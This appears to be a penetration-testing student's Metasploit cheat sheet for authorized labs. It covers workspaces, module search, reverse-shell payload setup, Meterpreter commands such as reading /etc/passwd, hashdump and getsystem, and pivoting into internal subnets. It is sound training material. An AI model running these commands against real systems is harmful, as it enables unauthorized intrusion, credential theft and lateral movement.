# Metasploit

How I use the Metasploit Framework in labs: database, modules, sessions, Meterpreter and pivoting. Authorized targets only.

## Start

```bash
sudo systemctl start postgresql
sudo msfdb init              # first time only: creates the database
msfconsole -q                # -q: no banner
```

```
msf6 > db_status             # "Connected to msf" = database OK
msf6 > help                  # all commands; help <command> for one
```

## Workspaces and the database

The database keeps hosts, services, credentials and loot per workspace. One workspace per lab.

```
workspace                    # list (current marked with *)
workspace -a lab1            # add and switch
workspace lab1               # switch
workspace -d lab1            # delete

db_nmap -sV -p- 10.10.10.5   # run nmap and store results
db_import /path/detail.xml   # or import an nmap -oX file

hosts                        # known hosts
services                     # known services; services -p 445 to filter
vulns                        # vulnerabilities found by modules
creds                        # credentials found
loot                         # files collected by post modules
hosts -R                     # set RHOSTS of the current module to the hosts listed
```

## Modules

| Type | What it is |
|---|---|
| `auxiliary` | scanners, enumeration, login checks: no payload |
| `exploit` | uses a vulnerability to run a payload |
| `payload` | what runs on the target after the exploit (shell, Meterpreter) |
| `post` | runs on a session: enumeration, credential gathering, pivoting |
| `encoder`, `nop`, `evasion` | change how a payload looks |

Searching:

```
search eternalblue
search type:auxiliary name:smb
search cve:2017-0144
search platform:linux type:exploit vsftpd
```

The `Rank` column (excellent, great, good, normal...) says how reliable and safe a module is. The `Check` column says whether it supports `check`.

## Using a module

```
use auxiliary/scanner/smb/smb_version     # or: use 3 (number from search)
info                         # description, options, references
show options                 # required options are marked "yes"
show advanced
set RHOSTS 10.10.10.5        # one IP, a range, a CIDR or file:/path/hosts.txt
setg RHOSTS 10.10.10.5       # global: stays set for every module
unset RHOSTS
run                          # same as exploit
back                         # leave the module
```

Exploit modules also need a payload and where to call back:

```
show payloads                # compatible payloads only
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST tun0               # my IP; an interface name works too
set LPORT 4444
show targets                 # OS/version variants, if the module has them
check                        # is the target vulnerable? (if supported; does not exploit)
exploit -j                   # run as a background job
```

Payload names:

- `.../meterpreter/reverse_tcp` (with `/` between): **staged**. A small first stage downloads the rest. Needs a Metasploit handler.
- `.../meterpreter_reverse_tcp` (with `_`): **stageless**. Everything in one piece.
- `reverse_tcp`: the target connects back to me (works through most firewalls). `bind_tcp`: I connect to a port the target opens.

## Auxiliary modules I use for enumeration

| Module | What for |
|---|---|
| `scanner/portscan/tcp` | port scan from inside Metasploit (useful through a pivot) |
| `scanner/smb/smb_version`, `smb_enumshares`, `smb_enumusers` | SMB |
| `scanner/ftp/ftp_version`, `ftp_anonymous` | FTP |
| `scanner/http/http_version`, `dir_scanner`, `robots_txt` | web |
| `scanner/ssh/ssh_version` | SSH |
| `scanner/mysql/mysql_version` | MySQL |
| `scanner/snmp/snmp_enum` | SNMP |
| `scanner/smtp/smtp_enum` | SMTP user enumeration |

There are also `*_login` modules that test credentials (ssh, ftp, smb, mysql). They are part of the course; in a lab I only use them with the wordlists the exercise expects, and I note that real engagements usually restrict credential testing.

## Sessions and jobs

```
sessions                     # list (sessions -l)
sessions -i 1                # interact with session 1
background                   # (or Ctrl+Z) back to msfconsole, session stays open
sessions -u 1                # upgrade a plain shell session to Meterpreter
sessions -k 1                # close
jobs                         # background jobs (handlers, exploit -j)
jobs -K                      # kill all jobs
```

A handler for a payload started outside Metasploit:

```
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
exploit -j
```

## Meterpreter

```
sysinfo                      # OS, architecture, hostname
getuid                       # which user I am
getprivs                     # privileges (Windows)
ps                           # processes
migrate <pid>                # move into another process (more stable, or right architecture)
pwd ; ls ; cd ; cat file
search -f *.conf             # find files
download /etc/passwd ; upload tool /tmp/tool
ipconfig ; route ; arp       # network view: look for other networks
shell                        # a system shell (Ctrl+Z to go back to Meterpreter)
run post/multi/recon/local_exploit_suggester   # suggests local privilege escalation modules
getsystem                    # Windows: try to become SYSTEM
hashdump                     # Windows: password hashes (needs SYSTEM)
```

Post modules run against a session:

```
use post/linux/gather/enum_system
set SESSION 1
run
```

## Pivoting

When a compromised host can reach a network I cannot (see [shells-and-pivoting.md](shells-and-pivoting.md)):

```
use post/multi/manage/autoroute         # route the session's subnets through it
set SESSION 1
set SUBNET 172.16.5.0                   # optional: without it, every subnet the host knows
set NETMASK 255.255.255.0               # the default; SUBNET is the network address only
run

route print                             # check the route
# (the old Meterpreter command "run autoroute -s ..." is a deprecated script: use the module)

use auxiliary/scanner/portscan/tcp      # scan the internal network through the pivot
set RHOSTS 172.16.5.0/24
set PORTS 22,80,445
run

portfwd add -l 8080 -p 80 -r 172.16.5.10   # inside Meterpreter: my localhost:8080 -> internal host port 80
```

nmap does not go through Metasploit routes by itself: for that, `auxiliary/server/socks_proxy` plus proxychains, or use the Metasploit scanners as above.

## msfvenom (concept)

`msfvenom` builds a standalone payload file (an executable, a script, a web shell) that connects back to a `multi/handler`. Payload, LHOST, LPORT and the format (`-f`) must match what the handler expects. `msfvenom -l payloads` and `msfvenom -l formats` list the options.

## Productivity

```
spool /home/kali/lab1/msf.log    # save the whole console output (for the report)
makerc /home/kali/lab1/cmds.rc   # save the commands I typed
msfconsole -r cmds.rc            # replay them (resource script)
setg LHOST tun0                  # set once per lab
```

## Mistakes I want to avoid

- Wrong `LHOST`: on VPN labs it is the `tun0` address, not `eth0`.
- Firing exploits without `check` or without reading `info`.
- Forgetting `workspace`: results from different labs get mixed.
- Not saving the output: `spool` from the start.
